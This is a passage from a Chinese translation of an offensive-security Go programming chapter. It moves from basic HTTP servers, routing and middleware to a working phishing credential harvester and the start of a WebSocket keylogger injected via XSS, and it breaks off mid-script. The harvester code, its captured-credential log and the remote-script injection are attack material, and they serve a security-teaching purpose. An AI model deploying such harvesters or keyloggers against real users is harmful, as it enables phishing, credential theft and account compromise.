# 第4章：HTTP 服务器、路由和中间件

## 摘要

如果你知道如何从零开始编写 HTTP 服务器，就可以为社会工程、命令与控制（C2）传输，或者你自己工具的 API 和前端等场景创建定制逻辑。幸运的是，Go 有一个出色的标准包——`net/http`——用来构建 HTTP 服务器；它不仅足以高效地编写简单的服务器，也足以编写复杂、功能齐全的 Web 应用程序。

除了标准包，你还可以借助第三方包来加快开发，省去模式匹配之类繁琐的工作。这些包能帮你处理路由、构建中间件、校验请求等任务。

本章中，你将先通过一些简单的应用来探讨构建 HTTP 服务器所需的各种技术，然后运用这些技术创建两个社会工程应用——凭证收集服务器和键盘记录服务器——并实现 C2 通道的多路复用。

## HTTP 服务器基础

本节通过构建简单的服务器、路由器和中间件，探讨 `net/http` 包和一些有用的第三方包。本章后面会在这些基础上扩展，给出更邪恶的示例。

### 构建简单的服务器

清单 4-1 中的代码启动了一个服务器，它只处理对单个路径的请求。（本书所有清单都位于 GitHub 仓库 https://github.com/blackhat-go/bhg/ 中。）服务器会查找包含用户名的 URL 参数 `name`，并用定制的问候语作为响应。

```go
package main

import (
	"fmt"
	"net/http"
)

func hello(w http.ResponseWriter, r *http.Request) {
	fmt.Fprintf(w, "Hello %s\n", r.URL.Query().Get("name"))
}

func main() {
	http.HandleFunc("/hello", hello) ❶
	http.ListenAndServe(":8000", nil) ❷
}
```

*清单 4-1：Hello World 服务器（[/ch-4/hello_world/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/hello_world/main.go)）*

这个简单的例子在 `/hello` 处公开了一个资源，该资源获取 `name` 参数并将其值回显给客户端。在 `main()` 函数中，`http.HandleFunc()` ❶ 带有两个参数：一个是字符串，即你要让服务器查找的 URL 路径模式；另一个是函数，它负责实际处理请求。如果愿意，你也可以直接写匿名内联函数。本例中，传入的是前面定义好的 `hello()` 函数。

`hello()` 函数处理请求，并向客户端返回一条问候消息。它本身接收两个参数。第一个是 `http.ResponseWriter`，用于为请求写入响应；第二个是指向 `http.Request` 的指针，用于读取传入请求中的信息。注意，你并没有在 `main()` 中调用 `hello()` 函数，只是告诉 HTTP 服务器：任何对 `/hello` 的请求都交给名为 `hello()` 的函数处理。

那么，`http.HandleFunc()` 在底层究竟做了什么？Go 文档指出，它把处理器注册到 `DefaultServerMux` 上。`ServerMux` 是 server multiplexer（服务器多路复用器）的缩写，这个说法听起来花哨，其实只是指底层代码能够按模式把多个 HTTP 请求分发给对应的函数。它借助 goroutine 来完成，每收到一个请求就启动一个 goroutine。导入 `net/http` 包时会创建一个 `ServerMux` 并挂在该包的命名空间上，这就是 `DefaultServerMux`。

下一行调用的是 `http.ListenAndServe()` ❷，它接收一个字符串和一个 `http.Handler` 作为参数，并以第一个参数作为地址启动 HTTP 服务器。本例中是 `:8000`，表示服务器在所有网络接口上监听 8000 端口。第二个参数 `http.Handler` 传入的是 `nil`，结果是该包使用 `DefaultServerMux` 作为底层处理器。很快你就会实现自己的 `http.Handler` 并传进去，但现在先用默认的即可。你也可以使用 `http.ListenAndServeTLS()`，正如它的名字所示，它使用 HTTPS 和 TLS 启动服务器，但需要额外的参数。

实现 `http.Handler` 接口只需要一个方法：`ServeHTTP(http.ResponseWriter, *http.Request)`。这很棒，因为它简化了自定义 HTTP 服务器的创建。你会发现很多第三方实现扩展了 `net/http` 的功能，添加了中间件、认证、响应编码等特性。

你可以使用 `curl` 来测试这个服务器：

```bash
$ curl -i http://localhost:8000/hello?name=alice
HTTP/1.1 200 OK
Date: Sun, 12 Jan 2020 01:18:26 GMT
Content-Length: 12
Content-Type: text/plain; charset=utf-8

Hello alice
```

太好了！你构建的服务器读取了 URL 中的 `name` 参数，并用问候语作出了回复。

### 构建简单的路由器

接下来构建一个简单的路由器，如清单 4-2 所示。它演示了如何通过检查 URL 路径来动态处理传入的请求。根据 URL 是否包含路径 `/a`、`/b` 或 `/c`，程序会分别打印 `Executing /a`、`Executing /b` 或 `Executing /c`；对其他所有路径，则打印 `404 Not Found` 错误。

```go
package main

import (
	"fmt"
	"net/http"
)

type router struct { ❶
}

func (r *router) ServeHTTP(w http.ResponseWriter, req *http.Request) { ❷
	switch req.URL.Path { ❸
	case "/a":
		fmt.Fprint(w, "Executing /a")
	case "/b":
		fmt.Fprint(w, "Executing /b")
	case "/c":
		fmt.Fprint(w, "Executing /c")
	default:
		http.Error(w, "404 Not Found", 404)
	}
}

func main() {
	var r router
	http.ListenAndServe(":8000", &r) ❹
}
```

*清单 4-2：简单的路由器（[/ch-4/simple_router/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/simple_router/main.go)）*

首先，你定义了一个名为 `router`、没有任何字段的新类型 ❶，用它来实现 `http.Handler` 接口。为此，必须定义 `ServeHTTP()` 方法 ❷。该方法对请求的 URL 路径使用 `switch` 语句 ❸，根据路径执行不同的逻辑，默认动作是返回 `404 Not Found` 响应。在 `main()` 中，你创建了一个 `router` 实例，并把它的指针传给 `http.ListenAndServe()` ❹。

在终端里试一试：

```bash
$ curl http://localhost:8000/a
Executing /a
$ curl http://localhost:8000/d
404 Not Found
```

一切按预期运行：对于包含 `/a` 路径的 URL，程序返回 `Executing /a`；对于不存在的路径，则返回 404 响应。这只是个简单的例子，你将要用到的第三方路由器有复杂得多的逻辑，但它应该能让你对其工作原理有个基本了解。

### 构建简单的中间件

现在来构建中间件。它是一种包装层，会对所有传入的请求执行，而不管目标函数是什么。在清单 4-3 的例子中，你将创建一个记录器，显示请求处理的开始和结束时间。

```go
package main

import (
	"fmt"
	"log"
	"net/http"
)

type logger struct { ❶
	Inner http.Handler
}

func (l *logger) ServeHTTP(w http.ResponseWriter, r *http.Request) { ❷
	log.Println("start")
	l.Inner.ServeHTTP(w, r) ❸
	log.Println("finish")
}

func hello(w http.ResponseWriter, r *http.Request) {
	fmt.Fprint(w, "Hello\n")
}

func main() {
	f := http.HandlerFunc(hello) ❹
	l := logger{Inner: f} ❺
	http.ListenAndServe(":8000", &l) ❻
}
```

*清单 4-3：简单的中间件（[/ch-4/simple_middleware/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/simple_middleware/main.go)）*

实际上，你是在创建一个外层处理器：每收到一个请求，它就在服务器上记录一些信息，然后调用你的 `hello()` 函数。也就是把日志逻辑包装在你的函数外面。

与路由器的例子一样，你定义了一个名为 `logger` 的新类型，但这次它有一个 `Inner` 字段，其本身就是一个 `http.Handler` ❶。在 `ServeHTTP()` 的定义中 ❷，你用 `log()` 打印请求的开始和结束，并在两者之间调用内部处理器的 `ServeHTTP()` 方法 ❸。对客户端来说，请求是在内部处理器中结束的。在 `main()` 内，你使用 `http.HandlerFunc()` 把一个函数转成 `http.Handler` ❹，然后创建 `logger`，把 `Inner` 设置为刚创建的处理器 ❺。最后，用 `logger` 实例的指针启动服务器 ❻。

运行并发出一次请求，会输出两条消息，分别表示请求的开始和结束：

```bash
$ go build -o simple_middleware
$ ./simple_middleware
2020/01/16 06:23:14 start
2020/01/16 06:23:14 finish
```

接下来的几节会更深入地探讨中间件和路由，并使用几个我们喜欢的第三方包，它们能让你创建更动态的路由，并在链中执行中间件。我们还会讨论中间件在更复杂场景中的一些用例。

### 使用 `gorilla/mux` 包进行路由

如清单 4-2 所示，你可以用路由把请求的路径匹配到某个函数，也可以用它把其他属性——比如 HTTP 方法或 Host 头——匹配到函数。Go 生态中有好几种第三方路由器，这里介绍其中一种：`gorilla/mux` 包。不过和其他事情一样，我们鼓励你在遇到其他包时，通过研究来扩展自己的知识。

`gorilla/mux` 是一个成熟的第三方路由包，支持基于简单和复杂的模式进行路由，功能包括正则表达式、参数匹配、方法匹配和子路由等。

下面通过几个例子来看看如何使用这个路由器。你不需要运行这些例子，因为很快就会在真正的程序里用到它们，但请随意动手尝试。

使用 `gorilla/mux` 之前，必须先 `go get` 它：

```bash
$ go get github.com/gorilla/mux
```

现在可以开始路由了。使用 `mux.NewRouter()` 创建路由器：

```go
r := mux.NewRouter()
```

返回的类型实现了 `http.Handler`，但还有许多其他相关方法，你最常用的是 `HandleFunc()`。例如，如果想定义一个新路由来处理对 `/foo` 模式的 GET 请求，可以这样写：

```go
r.HandleFunc("/foo", func(w http.ResponseWriter, req *http.Request) {
	fmt.Fprint(w, "hi foo")
}).Methods("GET") ❶
```

现在，由于调用了 `Methods()` ❶，只有 GET 请求才会匹配该路由，其他方法的请求都会返回 404 响应。你还可以在此基础上继续链式添加其他限定条件，比如 `Host(string)`，它匹配特定的 Host 头的值。下面的例子只匹配 Host 头设置为 `www.foo.com` 的请求：

```go
r.HandleFunc("/foo", func(w http.ResponseWriter, req *http.Request) {
	fmt.Fprint(w, "hi foo")
}).Methods("GET").Host("www.foo.com")
```

有时在请求路径中匹配并传入参数很有用（例如实现 RESTful API 时）。用 `gorilla/mux` 很容易做到。下面的例子会打印出请求路径中 `/users/` 后面的所有内容：

```go
r.HandleFunc("/users/{user}", func(w http.ResponseWriter, req *http.Request) {
	user := mux.Vars(req)["user"]
	fmt.Fprintf(w, "hi %s\n", user)
}).Methods("GET")
```

在路径定义中，使用大括号定义请求参数，可以把它看作一个具名的占位符。然后在处理器函数内调用 `mux.Vars()`，把请求对象传给它，它会返回一个 `map[string]string`——请求参数名到各自值的映射。你用具名占位符 `user` 作为键。因此，对 `/users/bob` 的请求会产生对 Bob 的问候：

```bash
$ curl http://localhost:8000/users/bob
hi bob
```

你还可以更进一步，使用正则表达式来限定传入的模式。例如，可以规定 `user` 参数必须是小写字母：

```go
r.HandleFunc("/users/{user:[a-z]+}", func(w http.ResponseWriter, req *http.Request) {
	user := mux.Vars(req)["user"]
	fmt.Fprintf(w, "hi %s\n", user)
}).Methods("GET")
```

现在，任何不匹配该模式的请求都会返回 404 响应：

```bash
$ curl -i http://localhost:8000/users/bob1
HTTP/1.1 404 Not Found
```

在下一节中，我们将扩展路由，加入使用其他库实现的中间件，这会让你处理 HTTP 请求时更加灵活。

### 使用 Negroni 构建中间件

前面展示的简单中间件记录了请求处理的开始和结束时间，然后返回响应。中间件不必对每个传入的请求都起作用，但大多数情况下确实如此。使用中间件的理由有很多，包括记录请求、对用户进行认证和授权、映射资源等。

例如，你可以编写一个执行基本认证的中间件：解析每个请求的认证头，验证提供的用户名和密码，如果凭证无效就返回 401 响应。你还可以把多个中间件函数链接起来，使一个执行完之后接着运行下一个。

对于本章前面创建的日志中间件，你只包装了一个函数。实际上这没什么用，因为你会想用不止一个中间件，而要做到这一点，就必须有能按链式依次执行它们的逻辑。从零开始写并不是特别难，但我们不必重复造轮子。这里将使用一个已经能做到这一点的成熟包：`negroni`。

`negroni` 包的地址是 [https://github.com/urfave/negroni/](https://github.com/urfave/negroni/)，它的优点是不会把你绑定到某个更大的框架上。你可以轻松地把它加到其他框架上，非常灵活，而且还自带了对许多应用都很有用的默认中间件。动手之前，先 `go get` 它：

```bash
$ go get github.com/urfave/negroni
```

虽然技术上可以把 `negroni` 用于全部应用逻辑，但这样做远非理想，因为它是专门为充当中间件而构建的，并不包含路由器。最好的做法是把 `negroni` 与另一个包结合使用，比如 `gorilla/mux` 或 `net/http`。下面就用 `gorilla/mux` 构建一个程序，让你熟悉 `negroni`，并直观地看到请求穿过中间件链时各操作的执行顺序。

首先，在某个目录命名空间下创建一个名为 `main.go` 的新文件，例如 `github.com/blackhat-go/bhg/ch-4/negroni_example/`。（如果你克隆了 BHG 的 GitHub 仓库，这个目录已经存在。）然后修改 `main.go`，加入下面的代码。

```go
package main

import (
	"net/http"

	"github.com/gorilla/mux"
	"github.com/urfave/negroni"
)

func main() {
	r := mux.NewRouter() ❶
	n := negroni.Classic() ❷
	n.UseHandler(r) ❸
	http.ListenAndServe(":8000", n)
}
```

*清单 4-4：Negroni 示例（[/ch-4/negroni_example/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/negroni_example/main.go)）*

首先，像本章前面那样调用 `mux.NewRouter()` ❶ 创建路由器。接下来是你与 `negroni` 包的第一次交互：调用 `negroni.Classic()` ❷，它会创建一个指向 Negroni 实例的新指针。

有不同的方式可以做到这一点：既可以使用 `negroni.Classic()`，也可以调用 `negroni.New()`。前者 `negroni.Classic()` 会设置默认中间件，包括请求日志记录器、能拦截 panic 并从中恢复的恢复（recovery）中间件，以及从同目录下的 public 文件夹提供文件的中间件；而 `negroni.New()` 函数不会创建任何默认中间件。

每种中间件都可以在 `negroni` 包中找到。例如，你可以这样使用恢复中间件：

```go
n.Use(negroni.NewRecovery())
```

接下来，调用 `n.UseHandler(r)` ❸ 把路由器添加到中间件栈中。在继续规划和构建中间件时，要考虑执行顺序。例如，你会希望负责检查认证的中间件先于需要认证的处理器函数运行。挂在路由器之前的中间件会先于你的处理器函数执行；挂在路由器之后的中间件则在处理器函数之后执行。顺序很重要。本例中你还没有定义任何自定义中间件，但很快就会了。

接着构建清单 4-4 中创建的服务器并运行，然后向 `http://localhost:8000` 发送 Web 请求。你应该会看到 `negroni` 的日志中间件向标准输出打印如下信息，其中包含时间戳、响应码、处理时间、host 和 HTTP 方法：

```bash
$ go build -s negroni_example
$ ./negroni_example
[negroni] 2020-01-19T11:49:33-07:00 | 404 | 1.0002ms | localhost:8000 | GET
```

有默认中间件固然不错，但真正的威力在于创建你自己的中间件。使用 `negroni`，只需调用几个方法就能把中间件添加到栈中。看看下面的代码，它创建了一个 `trivial` 中间件，打印一条消息，然后把执行传递给链中的下一个中间件：

```go
type trivial struct {
}

func (t *trivial) ServeHTTP(w http.ResponseWriter, r *http.Request, next http.HandlerFunc) { ❶
	fmt.Println("Executing trivial middleware")
	next(w, r) ❷
}
```

这个实现与之前的例子略有不同。之前你实现的是 `http.Handler` 接口，它要求 `ServeHTTP()` 方法接收两个参数：`http.ResponseWriter` 和 `*http.Request`。而在这个新例子中，你实现的不是 `http.Handler` 接口，而是 `negroni.Handler` 接口。

细微的差别在于，`negroni.Handler` 接口要求你实现的 `ServeHTTP()` 方法接收的不是两个而是三个参数：`http.ResponseWriter`、`*http.Request` 和 `http.HandlerFunc` ❶。`http.HandlerFunc` 参数代表链中的下一个中间件函数，这里把它命名为 `next`。你在 `ServeHTTP()` 内完成处理，然后调用 `next()` ❷，把最初收到的 `http.ResponseWriter` 和 `*http.Request` 的值传给它。这样就有效地把执行转移给链中的下一环。

但你仍然需要告诉 `negroni`，把你的实现作为中间件链的一部分。做法是调用 negroni 的 `Use` 方法，并把你实现的 `negroni.Handler` 实例传给它：

```go
n.Use(&trivial{})
```

用这种方式编写中间件很方便，因为可以轻松地把执行传递给下一个中间件。缺点是：你写的所有中间件都必须使用 `negroni`。举个例子，如果你要编写一个给响应添加安全头的中间件包，就会希望它实现 `http.Handler`，这样才能在其他应用栈中复用，因为大多数应用栈并不期望出现 `negroni.Handler`。关键在于，无论你的中间件用途如何，在非 `negroni` 的应用栈中使用 negroni 中间件时都可能出现兼容性问题，反之亦然。

还有另外两种方式可以告诉 `negroni` 使用你的中间件。第一种是你已经很熟悉的 `UseHandler(handler http.Handler)`；第二种是调用 `UseHandlerFunc(handlerFunc func(w http.ResponseWriter, r *http.Request))`。后者你不会经常用到，因为它不允许你放弃执行链中的下一个中间件。例如，如果你在编写执行认证的中间件，当凭证或会话信息无效时，就应该返回 401 响应并停止执行；用这种方式是做不到的。

### 使用 Negroni 添加认证

在继续之前，先修改上一节的示例来演示 context 的用法，它可以很方便地在函数之间传递变量。清单 4-5 中的例子使用 `negroni` 添加了认证中间件。

```go
package main

import (
	"context"
	"fmt"
	"net/http"

	"github.com/gorilla/mux"
	"github.com/urfave/negroni"
)

type badAuth struct { ❶
	Username string
	Password string
}

func (b *badAuth) ServeHTTP(w http.ResponseWriter, r *http.Request, next http.HandlerFunc) { ❷
	username := r.URL.Query().Get("username") ❸
	password := r.URL.Query().Get("password")
	if username != b.Username || password != b.Password {
		http.Error(w, "Unauthorized", 401)
		return ❹
	}
	ctx := context.WithValue(r.Context(), "username", username) ❺
	r = r.WithContext(ctx) ❻
	next(w, r)
}

func hello(w http.ResponseWriter, r *http.Request) {
	username := r.Context().Value("username").(string) ❼
	fmt.Fprintf(w, "Hi %s\n", username)
}

func main() {
	r := mux.NewRouter()
	r.HandleFunc("/hello", hello).Methods("GET")
	n := negroni.Classic()
	n.Use(&badAuth{
		Username: "admin",
		Password: "password",
	})
	n.UseHandler(r)
	http.ListenAndServe(":8000", n)
}
```

*清单 4-5：在处理器中使用 context（[/ch-4/negroni_example/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/negroni_example/main.go)）*

你添加了一个新的中间件 `badAuth`，用来模拟认证，纯粹用于演示 ❶。这个新类型有两个字段 `Username` 和 `Password`，并且实现了 `negroni.Handler`，因为它定义了前面讨论过的三参数版本的 `ServeHTTP()` 方法 ❷。在 `ServeHTTP()` 方法内，你先从请求中获取 username 和 password ❸，然后与自身的字段比较。如果 username 或 password 不正确，就停止执行，并向请求者返回 401 响应。

注意，你是在调用 `next()` 之前返回的 ❹，这会阻止链中剩余的中间件继续执行。如果凭证正确，接下来要经过一套相当冗长的流程，把用户名添加到请求的 context 中。你先调用 `context.WithValue()`，基于请求的 context 初始化一个新 context，并在其上设置名为 `username` 的变量 ❺；然后调用 `r.WithContext(ctx)` ❻，确保请求使用你的新 context。如果你打算用 Go 编写 Web 应用，就要熟悉这种模式，因为你会经常用到它。

在 `hello()` 函数中，你通过 `Context().Value(interface{})` 函数从请求的 context 中获取 username，该函数本身返回 `interface{}`。由于已经知道它是字符串，这里可以使用类型断言 ❼。如果无法保证类型，或者无法保证该值一定存在于 context 中，就要用 `switch` 来做转换。

构建并运行清单 4-5 的代码，向服务器发送几个请求，其中既有带正确凭证的，也有带错误凭证的。你应该会看到下面的输出：

```bash
$ curl -i http://localhost:8000/hello
HTTP/1.1 401 Unauthorized
Content-Type: text/plain; charset=utf-8
X-Content-Type-Options: nosniff
Date: Thu, 16 Jan 2020 20:41:20 GMT
Content-Length: 13

Unauthorized
$ curl -i 'http://localhost:8000/hello?username=admin&password=password'
HTTP/1.1 200 OK
Date: Thu, 16 Jan 2020 20:41:05 GMT
Content-Length: 9
Content-Type: text/plain; charset=utf-8

Hi admin
```

不带凭证发出请求，会使中间件返回 401 Unauthorized 错误。带着有效凭证发送同样的请求，则会得到一条只有通过认证的用户才能访问的超级机密问候语。

要消化的内容实在不少。到目前为止，你的处理器函数只是用 `fmt.Fprintf()` 向 `http.ResponseWriter` 实例写入响应。下一节将介绍用 Go 的模板包以更动态的方式返回 HTML。

### 使用模板生成 HTML 响应

模板允许你用 Go 程序中的变量动态生成内容，包括 HTML。很多语言都有可用来生成模板的第三方包。Go 有两个模板包：`text/template` 和 `html/template`。本章使用 HTML 这个包，因为它提供了你所需要的上下文感知编码。

Go 这个包的一个绝妙之处在于它能感知上下文：它会根据变量在模板中所处的位置，对变量进行不同的编码。例如，如果把一个字符串作为 URL 提供给 `href` 属性，该字符串会被 URL 编码；而同一个字符串如果渲染在 HTML 元素内，则会被 HTML 编码。

要创建并使用模板，首先要定义模板，其中包含占位符，用来标明要渲染的动态上下文数据。用过 Python 的 Jinja 的读者会觉得它的语法很眼熟。渲染模板时，你要传给它一个变量作为这个上下文。该变量可以是带有多个字段的复杂结构，也可以是简单的基本类型变量。

来看清单 4-6 中的示例，它创建了一个简单的模板，并用一段 JavaScript 填充占位符。这是个刻意设计的例子，用来演示如何动态填充返回给浏览器的内容。

```go
package main

import (
	"html/template"
	"os"
)

var x = ` ❶
<html>
  <body>
    Hello {{.}} ❷
  </body>
</html>
`

func main() {
	t, err := template.New("hello").Parse(x) ❸
	if err != nil {
		panic(err)
	}
	t.Execute(os.Stdout, "<script>alert('world')</script>") ❹
}
```

*清单 4-6：HTML 模板（[/ch-4/template_example/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/template_example/main.go)）*

你做的第一件事是创建名为 `x` 的变量来存储 HTML 模板 ❶。这里用代码中内嵌的字符串来定义模板，但大多数情况下，你会想把模板保存为单独的文件。注意，这个模板只不过是一个简单的 HTML 页面。在模板内，你用 `{{variable-name}}` 的约定来定义占位符，其中 `variable-name` 是上下文数据中你想要渲染的数据元素 ❷。记住，它可以是结构体或其他基本类型。本例中使用的是单独一个点，它告诉模板包你想在此处渲染整个上下文。由于这里只处理单个字符串，所以没问题；但如果有更大、更复杂的数据结构（如结构体），就可以在这个点后面加上字段名，只取你想要的字段。例如，如果你向模板传入一个带有 `Username` 字段的结构体，就可以用 `{{.Username}}` 渲染该字段。

接下来，在 `main()` 函数中，调用 `template.New(string)` 创建一个新模板 ❸，然后调用 `Parse(string)` 来确保模板格式正确并对其进行解析。这两个函数合起来返回一个指向 `Template` 的新指针。

虽然本例只用了一个模板，但模板是可以嵌入到其他模板中的。使用多个模板时，给它们命名很重要，这样才能调用它们。最后，调用 `Execute(io.Writer, interface{})` ❹，它使用作为第二个参数传入的变量处理模板，并把结果写入提供的 `io.Writer`。出于演示目的，这里使用 `os.Stdout`。传给 `Execute()` 方法的第二个参数就是用于渲染模板的上下文。

运行后会生成 HTML，你应该会注意到，作为上下文一部分提供的 script 标签和其他恶意字符都被正确编码了。Neat-o！

```bash
$ go build -o template_example
$ ./template_example
<html>
  <body>
    Hello &lt;script&gt;alert(&#39;world&#39;)&lt;/script&gt;
  </body>
</html>
```

关于模板我们还可以说很多：可以在其中使用逻辑运算符，可以配合循环和其他控制结构使用，可以调用内置函数，甚至可以定义并公开任意的辅助函数，大大扩展模板的能力。Double neat-o！我们建议你深入研究这些可能性。它们超出了本书的范围，但确实很强大。

不如把创建服务器和处理请求的基础知识放到一边，转而关注更邪恶的事情。来创建一个凭证收集器吧！

## 凭证收集

社会工程的主要手段之一是凭证收集（credential-harvesting）攻击。这类攻击诱使用户在原网站的克隆版本中输入凭证，从而捕获用户在特定网站上的登录信息。这种攻击对那些向互联网暴露单因素认证接口的组织很有效。一旦拿到用户的凭证，你就可以用它们登录真实网站上的账户，这通常会导致该组织的外围网络被初步攻破。

Go 是实施这类攻击的绝佳平台，因为它能快速搭建新的服务器，也很容易配置路由和解析用户提交的输入。你可以为凭证收集服务器添加许多定制和功能，但本例中，我们还是只讲基础。

首先，你需要克隆一个带有登录表单的站点，这方面有很多选择。实际操作中，你多半会想克隆目标正在使用的站点。不过本例中，我们克隆的是 Roundcube 站点。Roundcube 是一个开源的 Web 邮件客户端，不像 Microsoft Exchange 之类的商业软件那样常用，但同样足以说明这些概念。你将使用 Docker 来运行 Roundcube，因为这样更简单。

执行下面的命令就能启动你自己的 Roundcube 服务器。如果你不想运行 Roundcube 服务器也不用担心，练习的源代码中带有该站点的克隆。不过为了完整起见，我们还是把它写了进来：

```bash
$ docker run --rm -it -p 127.0.0.1:80:80 robbertkl/roundcube
```

该命令会启动一个 Roundcube 的 Docker 实例。如果你访问 `http://127.0.0.1:80`，会看到一个登录表单。通常你会用 `wget` 来克隆站点及其所需的全部文件，但 Roundcube 用到的 JavaScript 会让这种方式行不通。因此，你要改用 Google Chrome 来保存页面。在练习目录下，你会看到一个目录结构，如清单 4-7 所示。

```text
$ tree
.
+-- main.go
+-- public
   +-- index.html
   +-- index_files
       +-- app.js
       +-- common.js
       +-- jquery-ui-1.10.4.custom.css
       +-- jquery-ui-1.10.4.custom.min.js
       +-- jquery.min.js
       +-- jstz.min.js
       +-- roundcube_logo.png
       +-- styles.css
       +-- ui.js
    index.html
```

*清单 4-7：`/ch-4/credential_harvester/` 的目录清单*

`public` 目录中的文件是未经改动的、克隆下来的登录站点。你需要修改原来的登录表单，重定向输入的凭证，把它们发给你自己而不是合法的服务器。首先，打开 `public/index.html`，找到用 POST 发送登录请求的 form 元素，它看起来应该像下面这样：

```html
<form name="form" method="post" action="http://127.0.0.1/?_task=login">
```

你需要修改这个标签的 `action` 属性，让它指向你的服务器。把 `action` 改为 `/login`，别忘了保存。现在这一行应该像下面这样：

```html
<form name="form" method="post" action="/login">
```

为了正确渲染登录表单并捕获用户名和密码，你首先需要提供 `public` 目录中的文件，然后需要为 `/login` 编写一个 `HandleFunc` 来捕获用户名和密码。你还想把捕获的凭证存到文件中，并加上详细的日志记录。

这一切只需短短几十行代码就能搞定。清单 4-8 给出了完整的程序。

```go
package main

import (
	"net/http"
	"os"
	"time"

	log "github.com/Sirupsen/logrus" ❶
	"github.com/gorilla/mux"
)

func login(w http.ResponseWriter, r *http.Request) {
	log.WithFields(log.Fields{ ❷
		"time":       time.Now().String(),
		"username":   r.FormValue("_user"), ❸
		"password":   r.FormValue("_pass"), ❹
		"user-agent": r.UserAgent(),
		"ip_address": r.RemoteAddr,
	}).Info("login attempt")
	http.Redirect(w, r, "/", 302)
}

func main() {
	fh, err := os.OpenFile("credentials.txt", os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0600) ❺
	if err != nil {
		panic(err)
	}
	defer fh.Close()
	log.SetOutput(fh) ❻
	r := mux.NewRouter()
	r.HandleFunc("/login", login).Methods("POST") ❼
	r.PathPrefix("/").Handler(http.FileServer(http.Dir("public"))) ❽
	log.Fatal(http.ListenAndServe(":8080", r))
}
```

*清单 4-8：凭证收集服务器（[/ch-4/credential_harvester/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/credential_harvester/main.go)）*

首先值得注意的是，你导入了 `github.com/Sirupsen/logrus` ❶。这是一个结构化日志包，我们更喜欢用它来代替 Go 标准的 `log` 包，它提供了更多可配置的日志选项，更便于处理错误。要使用这个包，请确保事先运行过 `go get`。

接下来，定义 `login()` 处理器函数。希望这个模式你已经眼熟了。在该函数内，你用 `log.WithFields()` 写出捕获的数据 ❷：显示当前时间、请求者的 user-agent 和 IP 地址。你还调用 `FormValue(string)`，捕获提交的用户名（`_user`）❸ 和密码（`_pass`）❹ 的值。这些字段名是从 `index.html` 中得到的，只需分别找到用户名和密码对应的表单 input 元素。你的服务器必须与登录表单中字段的名称明确保持一致。

下面的片段摘自 `index.html`，展示了相关的 input 项，其中的元素名称是 `_user` 和 `_pass`：

```html
<td class="input"><input name="_user" id="rcmloginuser" required="required"
size="40" autocapitalize="off" autocomplete="off" type="text"></td>
<td class="input"><input name="_pass" id="rcmloginpwd" required="required"
size="40" autocapitalize="off" autocomplete="off" type="password"></td>
```

在 `main()` 函数中，你首先打开一个用来保存捕获数据的文件 ❺，然后调用 `log.SetOutput(io.Writer)`，把刚创建的文件句柄传给它，以配置日志包把输出写入该文件 ❻。接下来创建一个新路由器，并挂载 `login()` 处理器函数 ❼。

在启动服务器之前，你还要做一件看起来可能有些陌生的事：告诉路由器从某个目录提供静态文件 ❽。这样，你的 Go 服务器就明确知道静态文件——图像、JavaScript、HTML——放在哪里。Go 让这件事变得简单，并提供了针对目录遍历攻击的保护。由内向外看：先用 `http.Dir(string)` 定义要提供文件的目录，其结果作为输入传给 `http.FileServer(FileSystem)`，后者为该目录创建一个 `http.Handler`。你再用 `PathPrefix(string)` 把它挂载到路由器上。用 `/` 作为路径前缀，会匹配所有尚未找到匹配项的请求。注意，默认情况下，`FileServer` 返回的处理器是支持目录索引的，这可能会泄露一些信息。可以禁用这一功能，但这里不做介绍。

最后，像之前一样启动服务器。构建并运行清单 4-8 的代码后，打开浏览器访问 `http://localhost:8080`，试着在表单中提交一个用户名和密码，然后回到终端，退出程序，查看 `credentials.txt` 文件，内容如下：

```bash
$ go build -o credential_harvester
$ ./credential_harvester
^C
$ cat credentials.txt
INFO[0038] login attempt
ip_address="127.0.0.1:34040" password="p@ssw0rd1!" time="2020-02-13
21:29:37.048572849 -0800 PST" user-agent="Mozilla/5.0 (X11; Ubuntu; Linux x86_64;
rv:51.0) Gecko/20100101 Firefox/51.0" username=bob
```

看看这些日志！你可以看到提交的用户名是 `bob`，密码是 `p@ssw0rd1!`。你的恶意服务器成功处理了表单的 POST 请求，捕获了输入的凭证，并把它们保存到文件中供离线查看。作为攻击者，你接下来可以尝试用这些凭证对目标组织发起攻击，进而继续渗透。

在下一节中，你将学习这种凭证收集技术的一个变体：不再等待表单提交，而是创建一个键盘记录器来实时捕获按键。

## 使用 WebSocket API 记录按键

WebSocket API（WebSockets）是一种全双工协议，近年来越来越流行，现在很多浏览器都支持。它为 Web 应用的服务器和客户端提供了一种高效的相互通信方式。最重要的是，它允许服务器无需轮询就能向客户端发送消息。

WebSockets 适合用来构建聊天和游戏之类的“实时”应用，但你同样可以把它用于邪恶的目的，比如向应用中注入键盘记录器，以捕获用户按下的每一个键。首先，假设你发现了一个易受跨站脚本攻击（第三方可以借此在受害者浏览器中运行任意 JavaScript 的缺陷）的应用，或者你已经攻陷了一台 Web 服务器，可以修改应用的源代码。这两种情况都应该能让你引入一个远程 JavaScript 文件。你将构建服务器基础设施，来处理来自客户端的 WebSocket 连接，并处理传入的按键。

为了演示，你将使用 JS Bin（[http://jsbin.com](http://jsbin.com)）来测试你的 payload。JS Bin 是一个在线试验场，开发者可以在其中测试自己的 HTML 和 JavaScript 代码。在浏览器中打开 JS Bin，把下面的 HTML 粘贴到左侧栏中，完全替换掉默认代码：

```html
<!DOCTYPE html>
<html>
<head>
  <title>Login</title>
</head>
<body>
 <script src='http://localhost:8080/k.js'></script>
  <form action='/login' method='post'>
    <input name='username'/>
    <input name='password'/>
    <input type="submit"/>
  </form>
</body>
</html>
```

在屏幕右侧，你会看到渲染出来的表单。你可能已经注意到，其中包含一个 `src` 属性设置为 `http://localhost:8080/k.js` 的 script 标签。这将是创建 WebSocket 连接并把用户输入发送给服务器的 JavaScript 代码。

你的服务器需要做两件事：处理 WebSocket，以及提供 JavaScript 文件。先把 JavaScript 解决掉，毕竟这是一本讲 Go 的书，而不是讲 JavaScript 的书。（关于如何用 Go 编写 JavaScript，请参阅 [https://github.com/gopherjs/gopherjs/](https://github.com/gopherjs/gopherjs/)。）JavaScript 代码如下：

```javascript
(function() {
    var conn = new WebSocket("ws://{{.}}/ws");
    document.onkeypress = keypress;
